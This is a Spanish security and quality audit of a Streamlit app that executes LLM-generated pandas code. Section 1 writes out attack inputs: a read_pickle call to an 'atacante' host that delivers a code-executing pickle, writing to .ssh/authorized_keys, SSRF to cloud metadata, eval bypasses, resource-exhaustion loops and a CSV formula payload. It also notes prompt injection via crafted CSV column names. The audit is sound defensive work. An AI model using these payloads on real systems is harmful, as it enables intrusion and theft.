# Auditoría de la versión 1.x

Revisión completa del proyecto antes de la reescritura 2.0. Cada hallazgo se
verificó ejecutándolo, no solo leyendo el código.

---

## 1. Seguridad

### 1.1 CRÍTICO — Ejecución remota de código a través del "sandbox"

`src/safe_exec.py` validaba el código generado por el LLM con una **lista negra**
de nombres (`FORBIDDEN_CALL_NAMES`, `FORBIDDEN_ATTR_NAMES`). Cualquier método de
pandas que no estuviera en esa lista pasaba. `read_pickle` no estaba.

```python
# Esto superaba la validación y se ejecutaba:
result_df = pd.read_pickle("http://atacante/payload.pkl")
```

`pd.read_pickle` deserializa con `pickle`, que ejecuta `__reduce__` del objeto
serializado. **Verificado**: se construyó un pickle cuyo `__reduce__` devolvía
`(os.system, ("echo ... > pwned.txt",))`, se pasó por `execute_generated_code` y
el fichero `pwned.txt` apareció en el disco. Ejecución arbitraria de comandos con
los privilegios del servidor Streamlit.

El vector se dispara con que el LLM devuelva ese código: un CSV subido con
nombres de columna manipulados basta para intentar una inyección de prompt.

### 1.2 CRÍTICO — Escritura y lectura arbitraria de ficheros

La lista negra cubría `to_pickle`, `to_parquet`, `to_sql`, `to_feather` y
`to_hdf`, pero **no** `to_csv`, `to_excel`, `to_string` ni `to_clipboard`.

```python
df.to_csv("C:/Users/Jose/.ssh/authorized_keys")  # se ejecutaba
```

**Verificado**: `df.to_csv('escape_proof.txt')` creó el fichero.

Lo mismo en lectura: `read_html` (SSRF contra endpoints internos, incluido el de
metadatos de instancias cloud `169.254.169.254`), `read_sql`, `read_fwf`,
`read_xml`. Ninguno estaba en la lista.

### 1.3 ALTO — Evaluación dinámica por la puerta de atrás

`eval` y `exec` se bloqueaban **solo como funciones sueltas** (`ast.Name`). Como
métodos pasaban sin problema:

```python
result_df = df.eval("...")  # se ejecutaba
result_df = pd.eval("...")  # se ejecutaba
```

### 1.4 ALTO — Denegación de servicio trivial

No había límite de tiempo ni de memoria, y `while` no estaba bloqueado:

```python
while True:
    pass  # cuelga el servidor entero para todos los usuarios
result_df = pd.DataFrame({"x": [0] * 10**9})  # agota la RAM
```

El código se ejecutaba **en el propio proceso de Streamlit**, así que una sola
consulta tumbaba la aplicación.

### 1.5 ALTO — Fuga de datos personales a un tercero sin aviso

`build_schema_context` enviaba `df.head(8).to_dict()` a la API de OpenAI: ocho
filas completas con nombres de clientes, vendedores y cualquier columna presente.
No había aviso en la interfaz, ni forma de desactivarlo, ni redacción.

Para un dataset con datos de clientes reales, eso es una transferencia de datos
personales a un tercero fuera del control del usuario.

### 1.6 MEDIO — Inyección de fórmulas en las descargas (CSV injection)

`df.to_csv(...)` alimentaba directamente los botones de descarga. Una celda que
empiece por `=`, `+`, `-` o `@` se interpreta como **fórmula** al abrir el CSV en
Excel o Google Sheets:

```
=cmd|'/c calc'!A1
```

El atacante no es quien usa la app, sino quien le pasa el dataset; la víctima es
quien abre la descarga.

### 1.7 MEDIO — El límite de 50 MB llegaba tarde

La comprobación estaba en Python, pero Streamlit acepta por defecto **200 MB** y
carga el fichero completo en memoria *antes* de que el código lo vea. No existía
`.streamlit/config.toml`, así que el límite real eran 200 MB.

### 1.8 MEDIO — Trazas de error expuestas al navegador

`except Exception as exc: st.error(f"Error: {exc}")` envolvía toda la aplicación.
Los mensajes de excepción pueden contener rutas del sistema y fragmentos de
datos. Sin `showErrorDetails = "none"` en la configuración del cliente.

### 1.9 BAJO — `.env` con una clave real en el directorio de trabajo

El fichero `.env` contenía una `OPENAI_API_KEY` con aspecto de clave real.
**No está en el historial de git** (verificado con `git log --all -- .env`) y
`.gitignore` lo cubría correctamente. Aun así, conviene rotarla si el directorio
se ha compartido, comprimido o sincronizado alguna vez.

---

## 2. Errores de corrección

| # | Fichero | Problema | Efecto |
|---|---------|----------|--------|
| 2.1 | `local_engine.py:145` | `describe(datetime_is_numeric=True)` | El argumento **se eliminó en pandas 2.0**. `requirements.txt` pedía `pandas>=2.2.2`, así que la rama de "resumen estadístico" **siempre lanzaba `TypeError`**. Verificado. |
| 2.2 | `local_engine.py:90,110` | `pd.api.types.is_categorical_dtype` | Obsoleto desde pandas 2.2 (`FutureWarning`), eliminado en pandas 3. |
| 2.3 | `local_engine.py:278` | `if "más vendido" in q` | `q` viene de `_normalize_text`, que **quita los acentos**. La condición nunca podía ser cierta: rama muerta. |
| 2.4 | `local_engine.py:283` | `filtered[date_col].dt.month` | `_find_date_column` también acepta columnas por **nombre**; si una columna se llama `timestamp` pero es texto, `.dt` lanza `AttributeError`. |
| 2.5 | `local_engine.py:346` | `select_dtypes(include="number").columns[0]` | `IndexError` si el dataset no tiene columnas numéricas. |
| 2.6 | `ai_engine.py:101` | `json.loads(content)` sin `try` | Una respuesta no-JSON del modelo reventaba con un error críptico. |
| 2.7 | `ollama_engine.py:89` | `except Exception` genérico | Enmascaraba todos los fallos bajo "verifica que el modelo exista". |
| 2.8 | `app.py:291` | `st.slider(min_value=5, max_value=max(5, len(df)))` | Con menos de 5 filas, `min == max` y el slider falla. |
| 2.9 | `app.py:424` | `except Exception` sobre toda la UI | Cualquier fallo borraba la página entera, incluidas las pestañas. |
| 2.10 | `app.py:410` | `result_df.to_dict(orient="records")` para el historial | Ida y vuelta que **pierde los tipos**: al repintar el historial, las fechas eran texto y los gráficos salían distintos. |
| 2.11 | `app.py:209` | `st.session_state.analysis_cache[key] = ...` | Diccionario **sin límite**: cada pregunta guardaba un DataFrame en sesión para siempre. |
| 2.12 | `app.py:115-158` | `_enforce_most_sold_answer` | Parche que **sobrescribía silenciosamente la respuesta del LLM** con un cálculo fijo sobre `producto`/`unidades`. Solo funcionaba con el CSV de ejemplo y ocultaba los fallos reales del modelo. |
| 2.13 | `app.py:81` | `@st.cache_data` sobre `read_uploaded_file(uploaded_file)` | La caché de Streamlit es **global entre sesiones**: en un despliegue multiusuario, el dataset de un usuario podía servirse a otro. |

### 2.14 Descubierto durante la reescritura

- **`"id" in "unidades"` es cierto.** La heurística de identificadores usaba
  subcadenas, así que clasificaba `unidades` como columna identificadora y la
  excluía de las métricas. Ahora los identificadores cortos se comparan como
  palabra completa.
- **Un CSV de solo cabecera tumbaba la app.** Con 0 filas, la media de nulos es
  `NaN` y `round(NaN)` lanza `ValueError`.
- **`st.rerun()` tras pulsar un botón re-dispara el botón**, de modo que la
  pregunta se respondía y se pintaba dos veces.

---

## 3. Arquitectura y mantenibilidad

- **`ai_engine.py` y `ollama_engine.py` eran el mismo fichero duplicado**: mismo
  `SYSTEM_PROMPT`, mismo `build_schema_context`, mismo parseo. Un cambio había
  que hacerlo dos veces.
- **`app.py` mezclaba UI, orquestación, caché y lógica de negocio** en 425
  líneas; nada de eso se podía probar sin levantar Streamlit.
- **Cero tests.** Ningún test, ninguna CI, ningún linter configurado.
- **Sin `pyproject.toml`**, sin `LICENSE`, sin `Dockerfile`.
- **`src/` sin `__init__.py`** y dependencias sin acotar (`>=` sin tope), de modo
  que la salida de pandas 3 rompería el proyecto sin aviso.
- **`numpy` se importaba sin estar en `requirements.txt`** (llegaba de rebote por
  pandas).
- **Ningún logging.** Los fallos solo se veían en la consola del navegador.

---

## 4. Diseño e interfaz

- **Los motores estaban hardcodeados al dataset de ventas.** El motor local solo
  respondía si existían columnas llamadas exactamente `producto` y `unidades`.
- **Las cuatro preguntas sugeridas eran fijas** y hablaban de "Diego Ramos" y
  "marzo" aunque el dataset subido fuese de otra cosa.
- **Había CSVs de ejemplo en `data/` pero ninguna forma de cargarlos desde la
  interfaz.**
- **Los gráficos usaban `px.bar` por defecto**, sin tema, sin modo oscuro, con
  etiquetas rotadas ilegibles cuando había muchas categorías.
- **Un resultado de un solo número se dibujaba como un gráfico de una sola
  barra**, un anti-patrón clásico: ese caso pide una cifra destacada.
- **`use_container_width`** está obsoleto desde Streamlit 1.49.
- **Sin estado vacío, sin filtro sobre los datos, sin exportación a Excel** y sin
  ninguna explicación de qué se envía a OpenAI.

---

## 5. Lo que estaba bien

Conviene decirlo, porque la base era razonable:

- **La idea de validar con AST antes de ejecutar es la correcta.** El fallo fue
  elegir lista negra en vez de lista de permitidos, no el enfoque.
- **Separar `src/` de `app.py`** ya apuntaba en la buena dirección.
- **Tres motores intercambiables** (reglas / local / nube) es una decisión de
  producto acertada: cubre el caso sin coste, el caso sin red y el caso de máxima
  calidad.
- **La caché por pregunta + dataset** era la optimización correcta para reducir
  llamadas al modelo.
- **Pedir JSON estructurado al modelo** con `response_format` en vez de parsear
  texto libre.
- **Los mensajes de error de OpenAI eran específicos y accionables** (401, 429,
  conexión), con enlace a facturación incluido.
- **El `.gitignore` cubría `.env` correctamente** y la clave nunca llegó a git.
- **Los datasets de prueba estaban pensados**: `ventas_falsas_4.csv` incluye
  unidades negativas y un precio atípico, justo lo que hace falta para probar
  detección de anomalías.
- **La pestaña de "Calidad y seguridad"** mostraba intención de transparencia;
  solo faltaba que lo que decía fuese cierto.
